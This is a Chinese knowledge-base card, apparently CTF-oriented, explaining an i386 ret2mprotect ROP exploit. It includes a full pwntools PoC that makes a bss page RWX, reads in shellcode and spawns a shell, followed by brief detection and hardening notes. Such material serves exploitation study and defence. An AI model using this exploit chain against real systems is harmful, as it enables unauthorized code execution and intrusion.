---
id: binary-pwn-rop-i386-ret2mprotect-pop3-read-shellcode
title: i386 静态程序 ret2mprotect：栈上布参调用 mprotect 把 bss 页改 RWX，再 read 写入 shellcode 跳转执行
type: scenario
domain: binary
path: binary/pwn/rop
technique: i386-cdecl-ret2mprotect-read-shellcode
tags:
- pwn
- rop
- mprotect
- i386
- 32bit
- nx-bypass
- shellcode
- static-linking
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1165
  verified_at: '2026-12-13T14:42:28+08:00'
  notes: 已对照原文及 5 张图片核对：i386 cdecl 栈上布参、双 pop3 gadget 消耗参数槽、mprotect 改页后 read 写入 shellcode 的链布局与原文 EXP 一致；checksec Canary 系 __stack_chk_fail_local 误报的说明与图 03 相符；PoC 未本机复跑；原文 64 位部分无实操内容，卡片只覆盖 32 位属合理
url: /docs/binary/pwn/rop/binary-pwn-rop-i386-ret2mprotect-pop3-read-shellcode/
draft: false
kb_aliases:
- ret2mprotect
- 32 位 mprotect 利用
- mprotect 改 bss 为 RWX
- pop ebx esi ebp ret 布参
- 静态链接 ret2shellcode mprotect
---

## 一句话结论

32 位静态链接程序开启 NX、程序内没有 system/`/bin/sh` 时，用栈溢出构造 ROP 链：先按 cdecl 约定在栈上布参调用 `mprotect(页对齐地址, 0x1000, 7)` 把一段可写内存页改成 RWX，再调用 `read(0, 同地址, 0x1000)` 从 stdin 读入 shellcode，链尾返回到该地址直接执行，完成 ret2shellcode。

## 原理

- `int mprotect(void *addr, size_t len, int prot)` 按页修改内存保护属性；`prot` 位值 PROT_READ=1、PROT_WRITE=2、PROT_EXEC=4，7 即 RWX。要求 `addr` 页对齐（4K 页起始地址）、`len` 为页大小整数倍，否则调用失败返回 -1，后续 shellcode 页仍为不可执行。
- NX 是页级属性，栈不可执行不代表 bss/数据段不可执行：只要对目标页调用 mprotect 加上 PROT_EXEC，写入该页的机器码即可运行。静态链接程序没有外部依赖、未开 PIE 时地址固定，mprotect/read 符号地址与可写区段起始地址都可直接硬编码。
- 32 位 i386 是 cdecl：函数参数不在寄存器，而是紧跟在返回地址之后的栈槽。通过溢出 ret 进入函数时，`[esp]` 是它的返回地址，`[esp+4]/[esp+8]/[esp+0xc]` 依次是 arg1/arg2/arg3。因此只需把 `mprotect` 地址放在覆盖后的返回地址处，紧随其后放「一个会消耗三个栈槽的 gadget 地址」和三个参数，mprotect 就能从栈上取到参数；它返回后跳到该 gadget。
- 选 `pop ebx; pop esi; pop ebp; ret`（或 `pop ebx; pop esi; pop edi; ret` 等连续三弹）作为「消耗三参」gadget：三个 pop 吃掉 mprotect 的三个参数槽，此时被弹出的寄存器值本身无所谓（cdecl 不用寄存器传参），gadget 的 ret 落到链上下一个函数地址。
- read 的调用同理：`read(int fd, void *buf, size_t count)` 三个参数槽由下一个 `pop3; ret` gadget 消耗，其 ret 恰好落到链的最后一项——即被 mprotect 改成 RWX 的目标地址，read 返回后 CPU 直接执行刚写入的 shellcode。
- 整条链的栈布局（每项 4 字节）：`mprotect | pop3 | addr | size | 7 | read | pop3 | 0 | addr | size | addr`，其中第二个 `pop3` 消耗 read 的 `0/addr/size` 三槽后 ret 到最后的 `addr`。

## 触发条件

- 32 位 ELF、静态链接、无 PIE（函数与区段地址固定），NX 开启；
- 存在可控制 EIP 的栈溢出（如无长度限制的读取写入固定栈缓冲区），溢出长度足够放整条链；
- 程序内可调用 mprotect 与 read（静态链接会把 libc 符号编进二进制），且能通过 ropper/ROPgadget 找到三连 pop + ret 型 gadget；
- 目标区段存在页对齐、可写、大小至少一页的内存（bss 或数据段尾部），页内不能已被其他映射占用；
- 若 checksec 显示 Canary found 但反汇编目标函数并无 canary 存取，多半是静态链接里的 `__stack_chk_fail_local` 触发了旧版 checksec 的误报，以 IDA 反汇编结果为准。

## 利用步骤

1. checksec 确认 Arch i386、NX enabled、No PIE；对静态程序注意上面说的 Canary 误报，逐个核对目标函数的栈帧。
2. IDA 定位溢出点，用 cyclic 或反汇编算出到 EIP 的偏移（示例为 `0x6C + 4`）。
3. 用 `ropper -f ./pwn --search "pop"` 在静态链接的二进制里找 `pop ebx; pop esi; pop ebp; ret` 之类三弹 gadget；用 `elf.sym['mprotect']`、`elf.sym['read']` 取函数地址。
4. 选一个页对齐的可写区段起始地址（示例 `0x80DA000`，大小 `0x1000`，prot=7）。
5. 构造两段链：`p32(mprotect)+p32(pop3)+p32(addr)+p32(0x1000)+p32(7)`，再 `p32(read)+p32(pop3)+p32(0)+p32(addr)+p32(0x1000)+p32(addr)`，前缀用填充覆盖到 EIP。
6. 发送 payload 第一个 read 读到 mprotect 的链后 bss 页变 RWX，read 等待第二段输入；发送 `asm(shellcraft.sh())`，read 返回即跳入 shellcode 拿 shell。
7. 若第二次输入未被读取或执行崩溃，检查：目标地址是否页对齐、gadget 是否确实连续三弹、链尾跳转地址是否等于 mprotect 的目标页地址、静态二进制里 mprotect 是否走到了正确的 syscall 包装（i386 系统调用号 125）。

## PoC

```python
from pwn import *
context(arch='i386', log_level='debug')
elf = ELF("./pwn")
mprotect_addr = elf.sym['mprotect']
read_addr = elf.sym['read']
pop3 = 0x80a019b            # pop ebx; pop esi; pop ebp; ret
page = 0x80DA000            # 页对齐的可写区段起始
size = 0x1000               # 页大小整数倍
prot = 7                    # RWX

p = remote(host, port)
payload  = b'a' * (0x6C + 4)
payload += p32(mprotect_addr) + p32(pop3) + p32(page) + p32(size) + p32(prot)
payload += p32(read_addr) + p32(pop3) + p32(0) + p32(page) + p32(size) + p32(page)
p.sendline(payload)
p.sendline(asm(shellcraft.sh()))
p.interactive()
```

## 变体与关联

- 64 位寄存器版同一思路：用 `pop rdi/pop rsi/pop rdx` 布参调 `mprotect` 再 read 写 bss，见 [[binary-pwn-rop-mprotect-bss-rwx-read-shellcode]]。
- i386 溢出空间不足放整条链时的栈迁移变体：借弹栈到 ecx + 跳 [ecx-4] gadget 把假栈帧搬到 bss 再 ret2mprotect，见 [[binary-pwn-rop-bss-fake-stack-frame-ecx-indirect-jump-mprotect-shellcode]]。
- 程序自身已经 mprotect 好 bss 页时无需 ROP 布参，直接覆盖返回地址到该页执行 shellcode，见 [[binary-pwn-stack-ret2shellcode-mprotect-bss-rwx-page]]。
- 二进制不含 mprotect 符号时，可改用 32 位 ret2syscall：`eax=125`（mprotect）`int 0x80`，再 `eax=3`（read）`int 0x80`；或直接 `execve("/bin/sh")` 系调用链。
- 静态链接且自带 `system` 与 `/bin/sh` 字符串时，ret2system 更直接，见 [[binary-pwn-rop-static-link-ret2system-sh]]。

## 检测与防御

- 加固：开启 PIE/ASLR 使 gadget、区段地址不可硬编码；全开 Canary 与 NX；尽量避免静态链接（gadget 丰富且地址固定）。
- 运行时检测：监控 mprotect(PROT_EXEC) 对匿名可写页的调用、进程内存出现本应为 rw- 的数据页变为 rwxp、read 之后控制流跳入 bss/数据段。
- 防御机制：W^X 策略禁止同一页同时可写可执行；seccomp 限制 mprotect 的 PROT_EXEC 使用或过滤 read+mprotect 组合。
